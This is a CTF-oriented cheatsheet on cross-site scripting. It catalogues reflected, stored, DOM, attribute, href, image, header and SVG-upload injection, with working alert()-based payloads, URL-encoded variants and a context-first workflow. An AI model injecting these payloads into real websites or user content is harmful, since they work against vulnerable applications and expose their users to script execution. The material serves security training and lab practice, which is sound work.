# Cross-Site Scripting (XSS) — CTF Cheatsheet

**Scope:** Authorized CTFs, labs, and intentionally vulnerable applications.

---

# 1. Reflected XSS

## What it is

Your payload enters through the request and is immediately reflected into the returned page.

Example:

```text
/search?q=hello
```

Page:

```html
Search results for: hello
```

Changing `q` changes what appears in the HTML.

## What to look for

```text
Search fields
Error messages
Username/name parameters
Language parameters
Redirect messages
Query parameters
Filter fields
Form values reflected on the page
URL parameters displayed in HTML
```

Common URLs:

```text
/search?q=test
/results?query=test
/profile?name=test
/error?message=test
/?lang=en
/page?title=test
```

## Step 1 — Reflection Test

Use a unique marker first:

```text
XSSMARKER123
```

Example:

```text
/search?q=XSSMARKER123
```

If you see:

```html
Search results for: XSSMARKER123
```

your input is being reflected.

Now inspect **where** the marker appears.

---

## Generic Test

```html
<script>alert(1)</script>
```

Alternative:

```html
<img src=x onerror=alert(1)>
```

## CTF Test

Use a recognizable marker:

```html
<script>alert("CTF_XSS")</script>
```

Alternative:

```html
<img src=x onerror=alert("CTF_XSS")>
```

This makes it obvious that your injected JavaScript executed.

## URL Version

```text
/search?q=<script>alert("CTF_XSS")</script>
```

URL encoded:

```text
/search?q=%3Cscript%3Ealert%28%22CTF_XSS%22%29%3C%2Fscript%3E
```

Image version:

```text
/search?q=%3Cimg%20src%3Dx%20onerror%3Dalert%28%22CTF_XSS%22%29%3E
```

## Success Looks Like

```text
Popup appears
→ JavaScript executed

Payload appears but does not execute
→ Check HTML context / encoding

Payload disappears
→ Filtering or sanitization may be happening
```

---

# 2. Stored XSS

## What it is

The application **stores your payload** and renders it later.

Unlike reflected XSS, you may not need to keep the payload in the URL.

Example:

```text
Submit comment
↓
Server stores comment
↓
Reload page
↓
Comment is rendered
↓
Payload executes
```

## What to look for

```text
Comment boxes
Profile biographies
Usernames/display names
Forum posts
Messages
Support tickets
Product reviews
Guestbooks
Status messages
Notes
Admin-visible submissions
Anything saved and displayed later
```

Particularly interesting:

```text
Comment
Review
Bio
Nickname
Description
Message
Title
Signature
```

## Reflection/Storage Test

Submit:

```text
STOREDMARKER123
```

Reload the page.

If:

```text
STOREDMARKER123
```

is still present, your input was stored.

Then inspect how it is inserted into the HTML.

## Generic Test

```html
<script>alert(1)</script>
```

Alternative:

```html
<img src=x onerror=alert(1)>
```

## CTF Test

```html
<script>alert("CTF_STORED_XSS")</script>
```

Alternative:

```html
<img src=x onerror=alert("CTF_STORED_XSS")>
```

## Success Looks Like

```text
Submit payload
↓
Reload/open affected page
↓
Popup executes again
```

That strongly indicates:

```text
Stored XSS
```

---

# 3. DOM-Based XSS

## What it is

DOM XSS happens in **browser-side JavaScript**.

The server may never receive the malicious payload.

JavaScript reads a value and places it into an unsafe HTML or JavaScript sink.

Example vulnerable code:

```javascript
const value = location.hash.slice(1);
result.innerHTML = value;
```

## What to look for

### JavaScript Sources

Look for:

```javascript
location.hash
location.search
location.href
document.URL
document.referrer
window.name
URLSearchParams
```

These obtain potentially attacker-controlled data.

### Dangerous Sinks

Look for:

```javascript
innerHTML
outerHTML
document.write()
insertAdjacentHTML()
eval()
```

Also investigate string input flowing into:

```javascript
setTimeout()
setInterval()
```

## Common URLs

```text
/page#hello
/page?name=hello
/search?q=hello
```

The `#fragment` is especially interesting.

Example:

```text
https://ctf.local/page#hello
```

## Generic Test

```text
#<img src=x onerror=alert(1)>
```

## CTF Test

```text
#<img src=x onerror=alert("CTF_DOM_XSS")>
```

Full URL:

```text
https://ctf.local/page#<img src=x onerror=alert("CTF_DOM_XSS")>
```

Encoded:

```text
https://ctf.local/page#%3Cimg%20src%3Dx%20onerror%3Dalert%28%22CTF_DOM_XSS%22%29%3E
```

## Important

Content after:

```text
#
```

is normally **not sent to the web server**.

So:

```text
Server-side sanitizer
```

may never see the payload.

Browser JavaScript does.

## Success Looks Like

```text
Changing #fragment triggers JavaScript
→ likely DOM XSS

Page source does not contain payload
but rendered DOM does
→ strong DOM XSS clue
```

---

# 4. Reflected XSS via HTML Attribute Manipulation

## What it is

Your input is reflected, but instead of being placed directly into HTML text, it appears **inside an HTML attribute**.

Example:

```html
<input value="USER_INPUT">
```

Normal input:

```text
Froilan
```

Result:

```html
<input value="Froilan">
```

A normal:

```html
<script>alert(1)</script>
```

may simply remain inside `value=""`.

You need to break out of the attribute.

## What to look for

Your marker appearing inside:

```html
value=""
title=""
class=""
id=""
data-*
alt=""
src=""
href=""
```

Examples:

```html
<input value="XSSMARKER123">
```

```html
<div title="XSSMARKER123">
```

```html
<img alt="XSSMARKER123">
```

Important signs:

```text
Your input is between quotes
Quotes are not escaped
< and > are filtered but quotes are accepted
HTML encoding behaves differently by character
```

## Generic Test

For double quotes:

```html
"><img src=x onerror=alert(1)>
```

Result may become:

```html
<input value="">
<img src=x onerror=alert(1)>
```

For single quotes:

```html
'><img src=x onerror=alert(1)>
```

## CTF Test

Double quote:

```html
"><img src=x onerror=alert("CTF_ATTRIBUTE_XSS")>
```

Single quote:

```html
'><img src=x onerror=alert("CTF_ATTRIBUTE_XSS")>
```

## URL Version

```text
?name="><img src=x onerror=alert("CTF_ATTRIBUTE_XSS")>
```

Encoded:

```text
?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%28%22CTF_ATTRIBUTE_XSS%22%29%3E
```

## Success Looks Like

Original:

```html
<input value="PAYLOAD">
```

becomes effectively:

```html
<input value="">
<img src=x onerror=...>
```

You escaped the original HTML attribute.

---

# 5. Stored XSS in Anchor Href Attribute

## What it is

Your stored input becomes the destination of an HTML link.

Example:

```html
<a href="USER_INPUT">My Website</a>
```

This commonly happens with profile website fields.

## What to look for

Fields asking for:

```text
Website
Homepage
Profile URL
Portfolio
Social media URL
Contact link
External URL
```

Inspect the generated HTML.

Example:

```html
<a href="https://example.com">Website</a>
```

Try changing the stored URL and seeing exactly how it appears in `href`.

## Generic Test

```text
javascript:alert(1)
```

Result:

```html
<a href="javascript:alert(1)">Website</a>
```

## CTF Test

```text
javascript:alert("CTF_HREF_XSS")
```

Result:

```html
<a href="javascript:alert('CTF_HREF_XSS')">Website</a>
```

Execution normally requires clicking the link.

## Success Looks Like

```text
Click stored link
↓
JavaScript executes
```

---

# 6. Manipulating Images with HTML Attributes

## What it is

Your input controls part of an `<img>` element.

Example:

```html
<img src="USER_INPUT">
```

or:

```html
<img src="/images/USER_INPUT">
```

If quotes are not escaped correctly, you may introduce another attribute.

## What to look for

```text
Avatar URL
Image URL
Profile picture URL
Banner URL
Thumbnail URL
Filename parameter
Image search
Image source field
```

Inspect for:

```html
<img src="XSSMARKER123">
```

or:

```html
<img src="/uploads/XSSMARKER123">
```

## Generic Test

```text
x" onerror="alert(1)
```

Possible result:

```html
<img src="x" onerror="alert(1)">
```

## CTF Test

```text
x" onerror="alert('CTF_IMAGE_XSS')
```

Result:

```html
<img src="x" onerror="alert('CTF_IMAGE_XSS')">
```

Since `x` is normally an invalid image, the browser triggers:

```text
onerror
```

## Other Event Handlers to Recognize

```text
onerror
onload
onclick
onmouseover
onfocus
```

---

# 7. Stored XSS via User-Agent

## What it is

The application records request headers such as your browser's User-Agent and later displays them inside an administrative interface or logs.

If those logs are rendered as HTML without escaping, the header can become Stored XSS.

## What to look for

Pages/features such as:

```text
Visitor logs
Access logs
Admin dashboard
Analytics
Browser information
Request history
Audit logs
Debug pages
IP history
Traffic monitor
```

Interesting HTTP headers include:

```text
User-Agent
Referer
X-Forwarded-For
Origin
```

## Normal Header

```http
User-Agent: Mozilla/5.0
```

## Generic Test

```http
User-Agent: <img src=x onerror=alert(1)>
```

## CTF Test

```http
User-Agent: <img src=x onerror=alert("CTF_HEADER_XSS")>
```

## Typical Flow

```text
Send request
↓
Server records User-Agent
↓
Payload is stored
↓
Admin/log page is opened
↓
Header rendered without encoding
↓
JavaScript executes
```

## Success Looks Like

Your normal browser request may appear harmless.

The payload executes only when:

```text
Logs / admin dashboard
```

are viewed.

That is why this is classified as **Stored XSS**.

---

# 8. Stored XSS via Image/SVG Upload

## What it is

An application permits a file upload that the browser later treats as active web content.

SVG is particularly important because it is an image format based on XML and can contain active elements depending on how it is served and embedded.

## What to look for

```text
Avatar upload
Image upload
Attachments
Profile pictures
SVG support
File preview
Logo upload
Banner upload
Direct uploaded-file URLs
```

Pay attention to:

```text
.svg
.html
.xhtml
.xml
```

Also investigate:

```text
Does validation only check extension?
Does the server check Content-Type?
Can uploaded files be accessed directly?
Is the SVG displayed inline?
Is it served as active SVG content?
```

## Generic SVG Test

```xml
<svg xmlns="http://www.w3.org/2000/svg"
     onload="alert(1)">
</svg>
```

## CTF Test

```xml
<svg xmlns="http://www.w3.org/2000/svg"
     onload="alert('CTF_UPLOAD_XSS')">
</svg>
```

Another form:

```xml
<svg xmlns="http://www.w3.org/2000/svg">
<script>alert("CTF_UPLOAD_XSS")</script>
</svg>
```

## Typical Flow

```text
Upload SVG
↓
Server accepts file
↓
Open uploaded file / preview
↓
Browser interprets SVG
↓
JavaScript executes
```

---

# 9. URL Testing for XSS

When a visible input appears sanitized, check whether the underlying request can be modified directly.

Suppose the application has:

```text
/search?q=hello
```

The frontend may reject:

```html
<script>
```

when typed into the search field.

But you can still investigate the actual URL parameter:

```text
/search?q=XSSMARKER123
```

Then:

```text
/search?q=<img src=x onerror=alert("CTF_XSS")>
```

Encoded:

```text
/search?q=%3Cimg%20src%3Dx%20onerror%3Dalert%28%22CTF_XSS%22%29%3E
```

## What to look for

Whenever you see:

```text
?
```

inspect every query parameter.

Example:

```text
/page?id=5&name=Froilan&lang=en&message=hello
```

Potential XSS parameters:

```text
name
lang
message
```

Do not automatically ignore:

```text
id
```

either. Test where each parameter appears.

Useful parameter names:

```text
q
query
search
name
username
title
message
error
lang
language
redirect
url
callback
return
next
view
page
```

---

# 10. URL Encoding

Characters commonly encoded in URLs:

| Character | Encoding |
| --------- | -------- |
| `<`       | `%3C`    |
| `>`       | `%3E`    |
| `"`       | `%22`    |
| `'`       | `%27`    |
| space     | `%20`    |
| `(`       | `%28`    |
| `)`       | `%29`    |
| `#`       | `%23`    |
| `&`       | `%26`    |

Example:

```html
<img src=x onerror=alert("CTF_XSS")>
```

becomes:

```text
%3Cimg%20src%3Dx%20onerror%3Dalert%28%22CTF_XSS%22%29%3E
```

Use encoding when special characters would otherwise interfere with the URL itself.

---

# 11. The Most Important XSS Step — Identify Context

Do **not** just keep throwing different payloads.

First submit:

```text
XSSMARKER123
```

Then inspect where it appears.

---

## HTML Text Context

Response:

```html
<div>XSSMARKER123</div>
```

Think:

```text
HTML injection
```

Generic:

```html
<img src=x onerror=alert(1)>
```

CTF:

```html
<img src=x onerror=alert("CTF_XSS")>
```

---

## Double-Quoted Attribute Context

Response:

```html
<input value="XSSMARKER123">
```

Think:

```text
Need to escape "
```

Generic:

```html
"><img src=x onerror=alert(1)>
```

CTF:

```html
"><img src=x onerror=alert("CTF_XSS")>
```

---

## Single-Quoted Attribute Context

Response:

```html
<input value='XSSMARKER123'>
```

Think:

```text
Need to escape '
```

Generic:

```html
'><img src=x onerror=alert(1)>
```

CTF:

```html
'><img src=x onerror=alert("CTF_XSS")>
```

---

## JavaScript String Context

Response:

```javascript
const username = 'XSSMARKER123';
```

Now your input is inside JavaScript rather than ordinary HTML.

Generic test:

```javascript
';alert(1);//
```

CTF test:

```javascript
';alert("CTF_XSS");//
```

Potential result:

```javascript
const username = '';alert("CTF_XSS");//';
```

---

## Href Context

Response:

```html
<a href="XSSMARKER123">Open</a>
```

Think:

```text
URL/scheme context
```

Test:

```text
javascript:alert("CTF_XSS")
```

---

# 12. If `<script>` Is Sanitized

Do not assume:

```text
<script> blocked
=
No XSS
```

Try identifying what is actually being filtered.

Alternative HTML elements include:

```html
<img src=x onerror=alert("CTF_XSS")>
```

```html
<svg onload=alert("CTF_XSS")>
```

```html
<input autofocus onfocus=alert("CTF_XSS")>
```

The key question is:

```text
What HTML/attribute context am I controlling?
```

not:

```text
Does <script> work?
```

---

# 13. Quick XSS Decision Tree

```text
Can my input be seen on the page?
            |
       YES / NO
        |       |
       YES     Check DOM JS
        |       |
        |       └→ location.hash/search → innerHTML?
        |                         |
        |                       DOM XSS
        |
Does it disappear after reload?
        |
   YES       NO
    |         |
Reflected   Stored
 XSS         XSS
```

Then inspect context:

```text
<div>INPUT</div>
→ HTML context

value="INPUT"
→ Attribute context

href="INPUT"
→ Href context

src="INPUT"
→ Image attribute context

<script>
let x='INPUT'
</script>
→ JavaScript context
```

---

# 14. XSS Quick Identification

```text
Payload appears immediately
→ Reflected XSS

Payload is saved and executes later
→ Stored XSS

Browser JavaScript reads URL/hash into unsafe sink
→ DOM-Based XSS

Input appears inside value="" / title=""
→ HTML Attribute XSS

Input appears inside href=""
→ Href XSS

Input controls <img src="">
→ Image Attribute XSS

User-Agent/other header displayed in logs
→ Header-Based Stored XSS

Uploaded SVG executes
→ Upload-Induced XSS
```

---

# 15. Pocket XSS Cheatsheet

```text
REFLECTION CHECK

XSSMARKER123
```

```text
REFLECTED XSS

Generic:
<script>alert(1)</script>

CTF:
<script>alert("CTF_XSS")</script>

Alternative:
<img src=x onerror=alert("CTF_XSS")>
```

```text
STORED XSS

Generic:
<script>alert(1)</script>

CTF:
<script>alert("CTF_STORED_XSS")</script>

Submit → Reload → Check execution
```

```text
DOM XSS

Generic:
#<img src=x onerror=alert(1)>

CTF:
#<img src=x onerror=alert("CTF_DOM_XSS")>
```

```text
ATTRIBUTE XSS

Double quote:
"><img src=x onerror=alert("CTF_XSS")>

Single quote:
'><img src=x onerror=alert("CTF_XSS")>
```

```text
HREF

Generic:
javascript:alert(1)

CTF:
javascript:alert("CTF_XSS")
```

```text
IMAGE ATTRIBUTE

Generic:
x" onerror="alert(1)

CTF:
x" onerror="alert('CTF_IMAGE_XSS')
```

```text
USER-AGENT

User-Agent: <img src=x onerror=alert("CTF_HEADER_XSS")>
```

```text
SVG UPLOAD

<svg xmlns="http://www.w3.org/2000/svg"
     onload="alert('CTF_UPLOAD_XSS')">
</svg>
```

---

# 16. What to Look for — Fast CTF Reference

```text
SEARCH FIELD
→ Reflected XSS

ERROR MESSAGE
→ Reflected XSS

?name=
?q=
?query=
?message=
?lang=
→ Reflected / Attribute XSS

COMMENTS
REVIEWS
BIO
FORUM POSTS
MESSAGES
→ Stored XSS

#fragment
→ DOM XSS

value="INPUT"
title="INPUT"
→ Attribute XSS

href="INPUT"
→ Href XSS

img src="INPUT"
→ Image Attribute XSS

VISITOR LOG
ADMIN LOG
ANALYTICS
→ Header/User-Agent Stored XSS

SVG / IMAGE UPLOAD
→ Upload-Induced XSS
```

---

# XSS CTF Workflow

```text
1. Find user-controlled input
        ↓
2. Submit unique marker
   XSSMARKER123
        ↓
3. Find where the marker appears
        ↓
4. Identify context
        ↓
5. Use generic alert(1)
        ↓
6. Replace with obvious CTF marker
   alert("CTF_XSS")
        ↓
7. Check URL parameters directly
   if frontend input is sanitized
        ↓
8. Check whether input is stored
        ↓
9. Check browser-side JavaScript
   for DOM XSS
```

The most useful habit during a CTF is:

**Marker → Context → Payload**

instead of randomly trying dozens of XSS payloads.
